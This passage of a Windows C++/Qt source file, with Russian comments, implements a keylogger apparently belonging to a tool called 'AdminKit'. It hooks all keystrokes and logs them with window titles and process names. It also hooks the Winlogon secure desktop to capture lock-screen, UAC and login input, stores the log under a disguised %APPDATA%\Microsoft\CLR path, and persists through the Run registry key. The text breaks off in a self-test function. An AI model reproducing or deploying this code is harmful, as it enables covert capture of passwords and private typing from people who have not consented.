#include "keylog.h"

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <QCoreApplication>
#include <QDir>
#include <QFile>
#include <QStringList>

#include <atomic>
#include <mutex>
#include <string>
#include <thread>
#include <vector>

namespace {

// ---------------------------------------------------------------------------
// Состояние.
//
// Логирование однопоточное в пределах одного хука: LL-хук вызывается
// в контексте поставившего его потока, поэтому у каждого потока свой
// буфер (Logger) и своя «последняя апертура». Общий только файл и превью.
// ---------------------------------------------------------------------------
struct Logger
{
    std::wstring pending;
    HWND lastFg = nullptr;
};

// Текущий логгер потока. Устанавливается до SetWindowsHookEx и живёт
// до снятия хука.
thread_local Logger *t_log = nullptr;

std::thread        g_thread;              // рабочий стол Default
std::thread        g_secureThread;        // рабочий стол Winlogon
std::atomic<bool>  g_running{ false };
std::atomic<bool>  g_debug{ false };
std::atomic<bool>  g_logMods{ false };
std::atomic<DWORD> g_tid{ 0 };
std::atomic<DWORD> g_tidSecure{ 0 };
std::atomic<DWORD> g_hookError{ 0 };

HHOOK        g_hook = nullptr;
HHOOK        g_hookSecure = nullptr;
HANDLE       g_log = INVALID_HANDLE_VALUE;
HANDLE       g_ready = nullptr;
std::wstring g_path;

std::mutex   g_writeMu;      // запись в общий файл
std::mutex   g_prevMu;       // живой индикатор
std::wstring g_prev;

std::atomic<int> g_secureState{ (int)KeyLog::SecureHook::Off };
std::atomic<DWORD> g_secureErr{ 0 };

HANDLE       g_stopEvent = nullptr;      // останавливает повышенный помощник
std::wstring g_stopEventName;

const size_t kFlushBytes = 64 * 1024;
const size_t kPrevMax = 400;

// ---------------------------------------------------------------------------
// запись
// ---------------------------------------------------------------------------
void write_utf8(const std::wstring &s)
{
    if (s.empty() || g_log == INVALID_HANDLE_VALUE)
        return;
    const int n = WideCharToMultiByte(CP_UTF8, 0, s.c_str(), static_cast<int>(s.size()),
                                      nullptr, 0, nullptr, nullptr);
    if (n <= 0)
        return;
    std::string u(static_cast<size_t>(n), '\0');
    WideCharToMultiByte(CP_UTF8, 0, s.c_str(), static_cast<int>(s.size()),
                        u.data(), n, nullptr, nullptr);
    DWORD wrote = 0;
    {
        // два потока пишут в один дескриптор: без мьютекса строки перемешаются
        std::lock_guard<std::mutex> lk(g_writeMu);
        if (g_log != INVALID_HANDLE_VALUE)
            WriteFile(g_log, u.data(), static_cast<DWORD>(n), &wrote, nullptr);
    }
}

void flush_log()
{
    if (!t_log || t_log->pending.empty())
        return;
    write_utf8(t_log->pending);
    t_log->pending.clear();
}

void append(const std::wstring &s)
{
    if (!t_log)
        return;
    if (t_log->pending.size() + s.size() > kFlushBytes)
        flush_log();
    t_log->pending += s;
}

std::wstring stamp()
{
    SYSTEMTIME st;
    GetLocalTime(&st);
    wchar_t b[64];
    swprintf_s(b, L"%04d-%02d-%02d %02d:%02d:%02d",
               st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond);
    return b;
}

std::wstring proc_name(HWND hwnd)
{
    DWORD pid = 0;
    if (hwnd)
        GetWindowThreadProcessId(hwnd, &pid);
    if (!pid)
        return L"?";
    HANDLE h = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    if (!h)
        return L"pid:" + std::to_wstring(pid);
    wchar_t path[1024];
    DWORD sz = 1024;
    std::wstring out;
    if (QueryFullProcessImageNameW(h, 0, path, &sz))
    {
        const wchar_t *base = wcsrchr(path, L'\\');
        out = base ? base + 1 : path;
    }
    CloseHandle(h);
    if (out.empty())
        out = L"pid:" + std::to_wstring(pid);
    return out;
}

void switch_window(HWND hwnd)
{
    if (!t_log)
        return;
    if (hwnd && !IsWindow(hwnd))
        hwnd = nullptr;

    flush_log();                 // хвост предыдущего окна - на диск
    t_log->lastFg = hwnd;

    wchar_t title[512] = L"";
    if (hwnd)
        GetWindowTextW(hwnd, title, 512);

    t_log->pending += L"\r\n--- ";
    t_log->pending += stamp();
    t_log->pending += L" | ";
    t_log->pending += proc_name(hwnd);
    t_log->pending += L" | ";
    t_log->pending += title;
    t_log->pending += L"\r\n";
}

// ---------------------------------------------------------------------------
// имена модификаторов и живой индикатор
// ---------------------------------------------------------------------------
std::wstring modifier_token(DWORD vk)
{
    switch (vk)
    {
    case VK_SHIFT:
    case VK_LSHIFT:   return L"<SHIFT>";
    case VK_RSHIFT:   return L"<RSHIFT>";
    case VK_CONTROL:
    case VK_LCONTROL: return L"<CTRL>";
    case VK_RCONTROL: return L"<RCTRL>";
    case VK_MENU:
    case VK_LMENU:    return L"<ALT>";
    case VK_RMENU:    return L"<RALT>";
    case VK_LWIN:     return L"<LWIN>";
    case VK_RWIN:     return L"<RWIN>";
    default:          return std::wstring();
    }
}

void push_preview(const std::wstring &t)
{
    if (t.empty())
        return;
    const std::wstring shown = (t == L" ") ? std::wstring(L"<SPACE>") : t;

    std::lock_guard<std::mutex> lk(g_prevMu);
    if (!g_prev.empty())
        g_prev += L' ';
    g_prev += shown;
    if (g_prev.size() > kPrevMax)
        g_prev.erase(0, g_prev.size() - kPrevMax);
}

// ---------------------------------------------------------------------------
// рабочий стол ввода
// ---------------------------------------------------------------------------
bool is_high_integrity()
{
    HANDLE h = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &h))
        return false;
    DWORD sz = 0;
    GetTokenInformation(h, TokenIntegrityLevel, nullptr, 0, &sz);
    if (!sz)
    {
        CloseHandle(h);
        return false;
    }
    std::vector<BYTE> buf(sz);
    bool high = false;
    if (GetTokenInformation(h, TokenIntegrityLevel,
                            reinterpret_cast<TOKEN_MANDATORY_LABEL *>(buf.data()), sz, &sz))
    {
        auto *ml = reinterpret_cast<TOKEN_MANDATORY_LABEL *>(buf.data());
        high = *GetSidSubAuthority(ml->Label.Sid, 0) >= 0x4000;
    }
    CloseHandle(h);
    return high;
}

std::wstring input_desktop_name()
{
    HDESK d = OpenInputDesktop(0, FALSE, DESKTOP_READOBJECTS);
    if (!d)
        return std::wstring();
    wchar_t name[256] = L"";
    DWORD need = 0;
    const BOOL ok = GetUserObjectInformationW(d, UOI_NAME, name,
                                              static_cast<DWORD>(sizeof(name)), &need);
    CloseDesktop(d);
    if (!ok)
        return std::wstring();
    return name;
}

// ---------------------------------------------------------------------------
// трансляция клавиши в текст
// ---------------------------------------------------------------------------
bool held(int vk)
{
    return (GetAsyncKeyState(vk) & 0x8000) != 0;
}

std::wstring key_text(DWORD vk, DWORD scan)
{
    const bool shift = held(VK_SHIFT);
    const bool ctrl  = held(VK_CONTROL);
    const bool alt   = held(VK_MENU);
    const bool win   = held(VK_LWIN) || held(VK_RWIN);

    switch (vk)
    {
    case VK_BACK:     return L"<BS>";
    case VK_TAB:      return shift ? L"<SHIFT+TAB>" : L"<TAB>";
    case VK_RETURN:   return L"<ENTER>";
    case VK_ESCAPE:   return L"<ESC>";
    case VK_PRIOR:    return L"<PGUP>";
    case VK_NEXT:     return L"<PGDN>";
    case VK_END:      return L"<END>";
    case VK_HOME:     return L"<HOME>";
    case VK_LEFT:     return L"<LEFT>";
    case VK_UP:       return L"<UP>";
    case VK_RIGHT:    return L"<RIGHT>";
    case VK_DOWN:     return L"<DOWN>";
    case VK_INSERT:   return L"<INS>";
    case VK_DELETE:   return L"<DEL>";
    case VK_SNAPSHOT: return L"<PRTSC>";
    case VK_PAUSE:    return L"<PAUSE>";
    case VK_APPS:     return L"<MENU>";
    case VK_LWIN:
    case VK_RWIN:     return L"<WIN>";
    case VK_CAPITAL:  return L"<CAPS>";
    case VK_NUMLOCK:  return L"<NUMLOCK>";
    case VK_SCROLL:   return L"<SCROLL>";
    // сами модификаторы пишутся отдельно и только по флагу
    case VK_SHIFT:
    case VK_LSHIFT:
    case VK_RSHIFT:
    case VK_CONTROL:
    case VK_LCONTROL:
    case VK_RCONTROL:
    case VK_MENU:
    case VK_LMENU:
    case VK_RMENU:
        return L"";
    }

    if (vk >= VK_F1 && vk <= VK_F24)
    {
        wchar_t b[16];
        swprintf_s(b, L"<F%u>", static_cast<unsigned>(vk - VK_F1 + 1));
        return b;
    }

    if (vk >= VK_NUMPAD0 && vk <= VK_NUMPAD9)
    {
        wchar_t b[16];
        swprintf_s(b, L"<KP%u>", static_cast<unsigned>(vk - VK_NUMPAD0));
        return b;
    }

    if (ctrl || alt || win)
    {
        std::wstring name;
        if ((vk >= 'A' && vk <= 'Z') || (vk >= '0' && vk <= '9'))
            name = std::wstring(1, static_cast<wchar_t>(vk));
        else if (vk == VK_SPACE)
            name = L"SPACE";

        if (!name.empty())
        {
            std::wstring s;
            if (ctrl) s += L"CTRL+";
            if (alt)  s += L"ALT+";
            if (win)  s += L"WIN+";
            s += name;
            return L"<" + s + L">";
        }
    }

    BYTE ks[256] = {};
    GetKeyboardState(ks);
    ks[VK_SHIFT]   = shift ? 0x80 : 0;
    ks[VK_CONTROL] = 0;
    ks[VK_MENU]    = 0;

    HWND fg = GetForegroundWindow();
    DWORD tid = fg ? GetWindowThreadProcessId(fg, nullptr) : GetCurrentThreadId();
    HKL hkl = GetKeyboardLayout(tid);

    wchar_t buf[16] = {};
    int r = ToUnicodeEx(vk, scan, ks, buf, 16, 0, hkl);
    if (r > 0)
    {
        for (int i = 0; i < r; ++i)
            if (buf[i] < 0x20 && buf[i] != 0)
                return L"";
        return std::wstring(buf, static_cast<size_t>(r));
    }

    // Раскладка активного окна не дала символа. Так бывает, когда ввод идёт
    // в чужой процесс с недоступным состоянием клавиатуры (экран блокировки,
    // LogonUI, окна SYSTEM): ToUnicodeEx возвращает 0 или -1.
    // Пробуем раскладку своего потока, затем прямой маппинг vk -> символ —
    // он не зависит от чужого HKL и спасает цифры и латиницу.
    if (r <= 0)
    {
        const HKL self = GetKeyboardLayout(0);
        if (self && self != hkl)
        {
            wchar_t b2[16] = {};
            const int r2 = ToUnicodeEx(vk, scan, ks, b2, 16, 0, self);
            if (r2 > 0)
            {
                for (int i = 0; i < r2; ++i)
                    if (b2[i] < 0x20 && b2[i] != 0)
                        return L"";
                return std::wstring(b2, static_cast<size_t>(r2));
            }
        }
    }

    {
        const UINT ch = MapVirtualKeyW(vk, MAPVK_VK_TO_CHAR);
        if (ch && !(ch & 0x80000000u))
        {
            wchar_t c = static_cast<wchar_t>(ch & 0xFFFFu);
            if (c >= 0x20)
            {
                if (shift && c >= L'a' && c <= L'z')
                    c = static_cast<wchar_t>(c - L'a' + L'A');
                return std::wstring(1, c);
            }
        }
    }

    // Ничего не вышло — хотя бы метка, чтобы провал не выглядел тишиной
    {
        wchar_t b[32];
        if (r == 0)
            swprintf_s(b, L"<unk:0x%02lX>", static_cast<unsigned long>(vk));
        else
            swprintf_s(b, L"<dead:0x%02lX>", static_cast<unsigned long>(vk));
        return b;
    }
}

// ---------------------------------------------------------------------------
// хук
// ---------------------------------------------------------------------------
LRESULT CALLBACK kb_proc(int code, WPARAM wparam, LPARAM lparam)
{
    if (code == HC_ACTION)
    {
        auto *k = reinterpret_cast<KBDLLHOOKSTRUCT *>(lparam);

        if (g_debug.load())
        {
            wchar_t b[128];
            swprintf_s(b, L"\r\n[dbg] w=0x%llX vk=0x%02lX flags=0x%lX\r\n",
                       static_cast<unsigned long long>(wparam), k->vkCode, k->flags);
            append(b);
        }

        if (wparam == WM_KEYDOWN || wparam == WM_SYSKEYDOWN)
        {
            HWND fg = GetForegroundWindow();
            if (!t_log || fg != t_log->lastFg)
                switch_window(fg);

            std::wstring t = key_text(k->vkCode, k->scanCode);
            const std::wstring mod = modifier_token(k->vkCode);

            if (t.empty() && g_logMods.load() && !mod.empty())
                t = mod;
            if (!t.empty())
                append(t);
            push_preview(t.empty() ? mod : t);
        }
    }
    return CallNextHookEx(nullptr, code, wparam, lparam);
}

bool open_log(const std::wstring &path)
{
    g_log = CreateFileW(path.c_str(), FILE_APPEND_DATA,
                        FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr,
                        OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (g_log == INVALID_HANDLE_VALUE)
        return false;

    LARGE_INTEGER sz{};
    if (GetFileSizeEx(g_log, &sz) && sz.QuadPart == 0)
    {
        const BYTE bom[3] = { 0xEF, 0xBB, 0xBF };
        DWORD w = 0;
        WriteFile(g_log, bom, 3, &w, nullptr);
    }
    return true;
}

// ---------------------------------------------------------------------------
// поток на рабочем столе Default
// ---------------------------------------------------------------------------
int g_deskStreak = 0;
bool g_secureDesk = false;
bool g_deskLogged = false;     // первый замер всегда пишем в лог

std::wstring desk_label(const std::wstring &name)
{
    return name.empty() ? std::wstring(L"недоступен") : name;
}

void check_desktop()
{
    const std::wstring name = input_desktop_name();
    const bool secure = name.empty() || _wcsicmp(name.c_str(), L"Default") != 0;

    // первый замер: сразу видно, на каком столе мы вообще сидим
    if (!g_deskLogged)
    {
        g_deskLogged = true;
        g_secureDesk = secure;
        append(L"\r\n--- [рабочий стол: " + desk_label(name) + L"] ---\r\n");
        flush_log();
        return;
    }

    if (secure == g_secureDesk)
    {
        g_deskStreak = 0;
        return;
    }
    if (++g_deskStreak < 4)      // ~1 c подтверждения: без дребезга на старте
        return;
    g_deskStreak = 0;
    g_secureDesk = secure;

    if (secure)
    {
        const bool covered = g_secureState.load() == (int)KeyLog::SecureHook::Active;
        append(L"\r\n--- [рабочий стол: " + desk_label(name) +
               (covered ? L" — пишет отдельный хук] ---\r\n"
                        : L" — ввод сюда не доходит] ---\r\n"));
        flush_log();
        return;
    }

    append(L"\r\n--- [рабочий стол: " + desk_label(name) + L" — ввод виден] ---\r\n");
    flush_log();

    if (g_hook)
    {
        UnhookWindowsHookEx(g_hook);
        g_hook = nullptr;
    }
    g_hook = SetWindowsHookExW(WH_KEYBOARD_LL, kb_proc, GetModuleHandleW(nullptr), 0);
}

void default_thread_main()
{
    MSG msg;
    PeekMessageW(&msg, nullptr, WM_USER, WM_USER, PM_NOREMOVE);
    g_tid.store(GetCurrentThreadId());

    Logger logger;
    t_log = &logger;

    g_hook = SetWindowsHookExW(WH_KEYBOARD_LL, kb_proc, GetModuleHandleW(nullptr), 0);
    if (!g_hook)
    {
        DWORD e = GetLastError();
        g_hookError.store(e ? e : 1);
    }
    if (g_ready)
        SetEvent(g_ready);

    if (!g_hook)
    {
        flush_log();
        t_log = nullptr;
        g_running.store(false);
        return;
    }

    const UINT_PTR timerId = SetTimer(nullptr, 1, 250, nullptr);

    {
        wchar_t host[128] = L"";
        DWORD hl = 128;
        GetComputerNameW(host, &hl);
        wchar_t user[128] = L"";
        DWORD ul = 128;
        GetUserNameW(user, &ul);

        std::wstring head = L"\r\n===== keylog start ";
        head += stamp();
        head += L" | ";
        head += host;
        head += L" | ";
        head += user;
        head += L" | file=";
        head += g_path;
        head += L" =====\r\n";
        append(head);
        flush_log();
    }

    while (GetMessageW(&msg, nullptr, 0, 0) > 0)
    {
        if (msg.message == WM_TIMER && msg.hwnd == nullptr && msg.wParam == timerId)
        {
            check_desktop();
            flush_log();
            continue;
        }
        TranslateMessage(&msg);
        DispatchMessageW(&msg);
    }

    flush_log();
    t_log = nullptr;
    UnhookWindowsHookEx(g_hook);
    g_hook = nullptr;
}

// ---------------------------------------------------------------------------
// поток на рабочем столе Winlogon (экран блокировки, UAC, вход).
//
// Открыть этот рабочий стол может только процесс с правами администратора:
// у него отдельный DACL и отдельная очередь ввода. Если прав нет —
// OpenDesktop вернёт ERROR_ACCESS_DENIED, и мы просто об этом сообщим.
// ---------------------------------------------------------------------------
void secure_thread_main()
{
    MSG msg;
    PeekMessageW(&msg, nullptr, WM_USER, WM_USER, PM_NOREMOVE);
    g_tidSecure.store(GetCurrentThreadId());

    HDESK desk = OpenDesktopW(L"Winlogon", 0, FALSE,
                              DESKTOP_READOBJECTS | DESKTOP_WRITEOBJECTS |
                              DESKTOP_HOOKCONTROL | READ_CONTROL);
    if (!desk)
    {
        const DWORD e = GetLastError();
        g_secureErr.store(e);
        g_secureState.store((int)(e == ERROR_ACCESS_DENIED
                                      ? KeyLog::SecureHook::NotElevated
                                      : KeyLog::SecureHook::Failed));
        return;
    }

    if (!SetThreadDesktop(desk))
    {
        g_secureErr.store(GetLastError());
        g_secureState.store((int)KeyLog::SecureHook::Failed);
        CloseDesktop(desk);
        return;
    }

    Logger logger;
    t_log = &logger;

    HHOOK h = SetWindowsHookExW(WH_KEYBOARD_LL, kb_proc, GetModuleHandleW(nullptr), 0);
    if (!h)
    {
        g_secureErr.store(GetLastError());
        g_secureState.store((int)KeyLog::SecureHook::Failed);
        CloseDesktop(desk);
        t_log = nullptr;
        return;
    }

    g_hookSecure = h;
    g_secureState.store((int)KeyLog::SecureHook::Active);

    append(L"\r\n--- [хук на защищённом рабочем столе активен] ---\r\n");
    flush_log();

    const UINT_PTR timerId = SetTimer(nullptr, 1, 250, nullptr);

    while (GetMessageW(&msg, nullptr, 0, 0) > 0)
    {
        if (msg.message == WM_TIMER && msg.hwnd == nullptr && msg.wParam == timerId)
        {
            flush_log();
            continue;
        }
        TranslateMessage(&msg);
        DispatchMessageW(&msg);
    }

    flush_log();
    t_log = nullptr;
    UnhookWindowsHookEx(h);
    g_hookSecure = nullptr;
    CloseDesktop(desk);
    g_secureState.store((int)KeyLog::SecureHook::Off);
}

void join_one(std::thread &th, std::atomic<DWORD> &tidRef)
{
    if (!th.joinable())
        return;
    for (int i = 0; i < 200 && tidRef.load() == 0; ++i)
        Sleep(10);
    const DWORD tid = tidRef.load();
    if (tid)
        PostThreadMessageW(tid, WM_QUIT, 0, 0);
    th.join();
    tidRef.store(0);
}

void join_threads()
{
    join_one(g_thread, g_tid);
    join_one(g_secureThread, g_tidSecure);
}

// ---------------------------------------------------------------------------
// Режим «только защищённый стол» — тело повышенного помощника.
// ---------------------------------------------------------------------------
void secure_only_run(HANDLE ready, HANDLE stopEv, HANDLE parent)
{
    MSG msg;
    PeekMessageW(&msg, nullptr, WM_USER, WM_USER, PM_NOREMOVE);
    g_tidSecure.store(GetCurrentThreadId());

    HDESK desk = OpenDesktopW(L"Winlogon", 0, FALSE,
                              DESKTOP_READOBJECTS | DESKTOP_WRITEOBJECTS |
                              DESKTOP_HOOKCONTROL | READ_CONTROL);
    if (!desk)
    {
        const DWORD e = GetLastError();
        g_secureErr.store(e);
        g_secureState.store((int)(e == ERROR_ACCESS_DENIED
                                      ? KeyLog::SecureHook::NotElevated
                                      : KeyLog::SecureHook::Failed));
        if (ready) SetEvent(ready);
        return;
    }

    if (!SetThreadDesktop(desk))
    {
        g_secureErr.store(GetLastError());
        g_secureState.store((int)KeyLog::SecureHook::Failed);
        CloseDesktop(desk);
        if (ready) SetEvent(ready);
        return;
    }

    Logger logger;
    t_log = &logger;

    HHOOK h = SetWindowsHookExW(WH_KEYBOARD_LL, kb_proc, GetModuleHandleW(nullptr), 0);
    if (!h)
    {
        g_secureErr.store(GetLastError());
        g_secureState.store((int)KeyLog::SecureHook::Failed);
        CloseDesktop(desk);
        t_log = nullptr;
        if (ready) SetEvent(ready);
        return;
    }

    g_hookSecure = h;
    g_secureState.store((int)KeyLog::SecureHook::Active);

    append(L"\r\n--- [хук на защищённом рабочем столе активен] ---\r\n");
    flush_log();
    if (ready)
        SetEvent(ready);

    const UINT_PTR timerId = SetTimer(nullptr, 1, 250, nullptr);

    while (GetMessageW(&msg, nullptr, 0, 0) > 0)
    {
        if (msg.message == WM_TIMER && msg.hwnd == nullptr && msg.wParam == timerId)
        {
            const bool stop = stopEv && WaitForSingleObject(stopEv, 0) == WAIT_OBJECT_0;
            const bool orphan = parent && WaitForSingleObject(parent, 0) == WAIT_OBJECT_0;
            if (stop || orphan)
            {
                PostQuitMessage(0);
                continue;
            }
            flush_log();
            continue;
        }
        TranslateMessage(&msg);
        DispatchMessageW(&msg);
    }

    flush_log();
    t_log = nullptr;
    UnhookWindowsHookEx(h);
    g_hookSecure = nullptr;
    CloseDesktop(desk);
    g_secureState.store((int)KeyLog::SecureHook::Off);
}

} // namespace

// ---------------------------------------------------------------------------
namespace KeyLog {

QString defaultPath()
{
    wchar_t buf[MAX_PATH] = L"";

    auto tryDir = [](const QString &base, const QString &leaf) -> QString {
        QDir().mkpath(base);
        return QDir(base).filePath(leaf);
    };

    const DWORD n = GetEnvironmentVariableW(L"APPDATA", buf, MAX_PATH);
    if (n > 0 && n < MAX_PATH)
        return tryDir(QString::fromWCharArray(buf) + QStringLiteral("\\Microsoft\\CLR"),
                      QStringLiteral("klog.txt"));

    const DWORD l = GetEnvironmentVariableW(L"LOCALAPPDATA", buf, MAX_PATH);
    if (l > 0 && l < MAX_PATH)
        return tryDir(QString::fromWCharArray(buf) + QStringLiteral("\\Microsoft\\CLR"),
                      QStringLiteral("klog.txt"));

    return QDir(QDir::tempPath()).filePath(QStringLiteral("klog.txt"));
}

QString activePath()
{
    if (!g_running.load())
        return QString();
    return QString::fromStdWString(g_path);
}

bool running()
{
    return g_running.load();
}

void setLogModifiers(bool on)
{
    g_logMods.store(on);
}

bool logModifiers()
{
    return g_logMods.load();
}

QString recentKeys(int maxChars)
{
    std::lock_guard<std::mutex> lk(g_prevMu);
    if (g_prev.empty())
        return QString();
    std::wstring tail = g_prev;
    if (maxChars > 0 && static_cast<int>(tail.size()) > maxChars)
        tail.erase(0, tail.size() - static_cast<size_t>(maxChars));
    return QString::fromStdWString(tail);
}

QString modifiersDown()
{
    QStringList parts;
    if (held(VK_SHIFT))
        parts << QStringLiteral("SHIFT");
    if (held(VK_CONTROL))
        parts << QStringLiteral("CTRL");
    if (held(VK_MENU))
        parts << QStringLiteral("ALT");
    if (held(VK_LWIN) || held(VK_RWIN))
        parts << QStringLiteral("WIN");
    if ((GetKeyState(VK_CAPITAL) & 1) != 0)
        parts << QStringLiteral("CAPS");
    return parts.join(QLatin1Char('+'));
}

SecureHook secureHookState()
{
    return static_cast<SecureHook>(g_secureState.load());
}

QString secureHookStatus()
{
    if (secureHelperReady())
        return QStringLiteral("экран блокировки: пишу (помощник)");

    switch (secureHookState())
    {
    case SecureHook::Active:
        return QStringLiteral("экран блокировки: пишу");
    case SecureHook::NotElevated:
        return QStringLiteral("экран блокировки: нужен админ");
    case SecureHook::Failed:
        return QStringLiteral("экран блокировки: сбой %1").arg(g_secureErr.load());
    case SecureHook::Checking:
        return QStringLiteral("экран блокировки: проверяю…");
    case SecureHook::Off:
    default:
        return QString();
    }
}

QString stopEventName()
{
    return QString::fromStdWString(g_stopEventName);
}

bool secureHelperReady()
{
    if (g_stopEventName.empty())
        return false;
    const std::wstring n = g_stopEventName + L"_ok";
    HANDLE h = OpenEventW(SYNCHRONIZE, FALSE, n.c_str());
    if (!h)
        return false;
    const bool ready = WaitForSingleObject(h, 0) == WAIT_OBJECT_0;
    CloseHandle(h);
    return ready;
}

int runSecureOnly(const QString &logPath, const QString &stopName, unsigned long parentPid)
{
    g_path = logPath.toStdWString();
    if (!open_log(g_path))
        return 2;

    HANDLE stopEv = stopName.isEmpty()
                        ? nullptr
                        : OpenEventW(SYNCHRONIZE, FALSE, stopName.toStdWString().c_str());
    HANDLE parent = parentPid ? OpenProcess(SYNCHRONIZE, FALSE, parentPid) : nullptr;

    HANDLE ready = CreateEventW(nullptr, TRUE, FALSE, nullptr);
    g_ready = ready;

    std::thread th(secure_only_run, ready, stopEv, parent);

    if (ready)
        WaitForSingleObject(ready, 5000);
    CloseHandle(ready);
    g_ready = nullptr;

    if (g_secureState.load() != (int)SecureHook::Active)
    {
        Logger logger;
        t_log = &logger;
        wchar_t b[256];
        swprintf_s(b, L"\r\n--- [!] Winlogon недоступен: ошибка %lu, токен %s ---\r\n",
                   g_secureErr.load(),
                   is_high_integrity()
                       ? L"HIGH"
                       : L"НЕ-HIGH — повышение не сработало, нужен новый вход в систему");
        append(b);
        flush_log();
        t_log = nullptr;

        if (th.joinable())
            th.join();
        if (g_log != INVALID_HANDLE_VALUE)
        {
            CloseHandle(g_log);
            g_log = INVALID_HANDLE_VALUE;
        }
        if (stopEv) CloseHandle(stopEv);
        if (parent) CloseHandle(parent);
        return 3;
    }

    // Живём до сигнала остановки: событие от AdminKit либо смерть родителя
    // (вторая проверка — внутри потока по таймеру).
    // Заодно поднимаем событие «готов», чтобы GUI видел, что помощник стоит.
    HANDLE okEv = nullptr;
    if (!stopName.isEmpty())
    {
        const std::wstring okName = stopName.toStdWString() + L"_ok";
        okEv = CreateEventW(nullptr, TRUE, FALSE, okName.c_str());
        if (okEv)
            SetEvent(okEv);
    }

    if (stopEv)
        WaitForSingleObject(stopEv, INFINITE);
    else
        Sleep(INFINITE);

    const DWORD tid = g_tidSecure.load();
    if (tid)
        PostThreadMessageW(tid, WM_QUIT, 0, 0);
    if (th.joinable())
        th.join();

    if (g_log != INVALID_HANDLE_VALUE)
    {
        CloseHandle(g_log);
        g_log = INVALID_HANDLE_VALUE;
    }
    if (okEv) CloseHandle(okEv);
    if (stopEv) CloseHandle(stopEv);
    if (parent) CloseHandle(parent);
    return 0;
}

bool start(const QString &path, bool debug, QString *error, bool logModifiers)
{
    if (g_running.load())
    {
        g_logMods.store(logModifiers);
        return true;
    }

    join_threads();

    const std::wstring wp = path.toStdWString();
    if (!open_log(wp))
    {
        if (error)
            *error = QStringLiteral("Не удалось открыть файл лога:\n%1\nОшибка %2.")
                         .arg(path).arg(GetLastError());
        return false;
    }

    g_path = wp;
    g_debug.store(debug);
    g_logMods.store(logModifiers);
    g_hookError.store(0);
    g_secureErr.store(0);
    g_deskLogged = false;
    g_deskStreak = 0;
    g_secureDesk = false;
    {
        std::lock_guard<std::mutex> lk(g_prevMu);
        g_prev.clear();
    }

    g_ready = CreateEventW(nullptr, TRUE, FALSE, nullptr);

    // событие остановки для повышенного помощника
    if (g_stopEvent)
    {
        CloseHandle(g_stopEvent);
        g_stopEvent = nullptr;
    }
    {
        wchar_t nm[160];
        swprintf_s(nm, L"Local\\klogstop_%lu_%llu",
                   GetCurrentProcessId(),
                   static_cast<unsigned long long>(GetTickCount64()));
        g_stopEventName = nm;
        g_stopEvent = CreateEventW(nullptr, TRUE, FALSE, nm);
    }

    g_running.store(true);

    g_thread = std::thread(&default_thread_main);

    const DWORD w = g_ready ? WaitForSingleObject(g_ready, 3000) : WAIT_FAILED;
    if (g_ready)
    {
        CloseHandle(g_ready);
        g_ready = nullptr;
    }

    if (w != WAIT_OBJECT_0 || g_hook == nullptr)
    {
        const DWORD e = g_hookError.load();
        join_threads();
        g_running.store(false);
        if (g_log != INVALID_HANDLE_VALUE)
        {
            CloseHandle(g_log);
            g_log = INVALID_HANDLE_VALUE;
        }
        if (error)
            *error = QStringLiteral("Не удалось поставить хук WH_KEYBOARD_LL (ошибка %1).")
                         .arg(e);
        return false;
    }

    // Второй хук — на защищённый рабочий стол. Пробуем в фоне: без прав
    // администратора он просто откажет, и это видно в статусе.
    g_secureState.store((int)SecureHook::Checking);
    g_secureThread = std::thread(&secure_thread_main);

    return true;
}

void stop()
{
    join_threads();
    g_running.store(false);
    g_secureState.store((int)SecureHook::Off);
    if (g_stopEvent)
    {
        SetEvent(g_stopEvent);       // гасим повышенный помощник
        CloseHandle(g_stopEvent);
        g_stopEvent = nullptr;
    }
    g_stopEventName.clear();
    {
        std::lock_guard<std::mutex> lk(g_prevMu);
        g_prev.clear();
    }
    if (g_log != INVALID_HANDLE_VALUE)
    {
        CloseHandle(g_log);
        g_log = INVALID_HANDLE_VALUE;
    }
}

bool setAutostart(bool on, const QString &path)
{
    HKEY hk = nullptr;
    LONG r = RegCreateKeyExW(HKEY_CURRENT_USER,
                             L"Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                             0, nullptr, 0, KEY_SET_VALUE, nullptr, &hk, nullptr);
    if (r != ERROR_SUCCESS)
        return false;

    if (on)
    {
        const QString cmd = QStringLiteral("\"%1\" --keylog \"%2\"")
                                .arg(QCoreApplication::applicationFilePath(), path);
        const std::wstring w = cmd.toStdWString();
        r = RegSetValueExW(hk, L"AdminKitKeyLog", 0, REG_SZ,
                           reinterpret_cast<const BYTE *>(w.c_str()),
                           static_cast<DWORD>((w.size() + 1) * sizeof(wchar_t)));
        RegCloseKey(hk);
        return r == ERROR_SUCCESS;
    }

    r = RegDeleteValueW(hk, L"AdminKitKeyLog");
    RegCloseKey(hk);
    return r == ERROR_SUCCESS || r == ERROR_FILE_NOT_FOUND;
}

bool autostartEnabled()
{
    HKEY hk = nullptr;
    if (RegOpenKeyExW(HKEY_CURRENT_USER,
                      L"Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                      0, KEY_QUERY_VALUE, &hk) != ERROR_SUCCESS)
        return false;
    const LONG r = RegQueryValueExW(hk, L"AdminKitKeyLog", nullptr, nullptr, nullptr, nullptr);
    RegCloseKey(hk);
    return r == ERROR_SUCCESS;
}

bool clearLog(const QString &path)
{
    if (path.isEmpty())
        return false;
    QFile f(path);
    if (!f.exists())
        return true;
    return f.open(QIODevice::WriteOnly | QIODevice::Truncate);
}

bool selfTest(const QString &path, QString *report)
{
    if (g_running.load())
    {
        if (report)
            *report = QStringLiteral("кейлоггер уже запущен");
        return false;
    }

    QString life;
    QString secureSeen;
    {
        QString err;
        const bool s1 = start(path, false, &err);
        const bool r1 = g_running.load();
        stop();
        const bool r1s = !g_running.load();

        const bool s2 = start(path, false, &err);
        const bool r2 = g_running.load();
        Sleep(400);                       // дать шанс второму хуку
        secureSeen = secureHookStatus();
        stop();
        const bool r2s = !g_running.load();

        life = QStringLiteral("start1=%1 running1=%2 stopped1=%3 | "
                              "start2=%4 running2=%5 stopped2=%6")
                   .arg(s1).arg(r1).arg(r1s).arg(s2).arg(r2).arg(r2s);
        if (!(s1 && r1 && r1s && s2 && r2 && r2s))
        {
            if (report)
                *report = QStringLiteral("жизненный цикл потока сломан\n%1\n%2")
                              .arg(life, err);
            return false;
        }
    }

    const std::wstring wp = path.toStdWString();
